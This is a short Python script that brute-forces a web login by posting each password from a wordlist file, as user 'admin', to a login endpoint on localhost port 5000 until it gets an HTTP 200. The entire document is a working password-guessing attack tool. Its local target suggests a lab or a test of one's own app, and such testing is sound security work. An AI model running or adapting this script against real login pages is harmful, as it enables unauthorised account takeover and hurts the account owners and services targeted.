import requests
import time

URL = "http://127.0.0.1:5000/login"
USERNAME = "admin"
WORDLIST_FILE = "wordlist.txt"

def main():
    with open(WORDLIST_FILE, "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    print(f"[*] Starting brute force on {URL} for user '{USERNAME}'")
    attempts = 0

    for pw in passwords:
        attempts += 1
        data = {"username": USERNAME, "password": pw}
        r = requests.post(URL, data=data)

        print(f"[{attempts}] Trying password='{pw}' -> {r.status_code}")

        if r.status_code == 200:
            print(f"[SUCCESS] Password found: {pw}")
            break

        time.sleep(0.05)

if __name__ == "__main__":
    main()
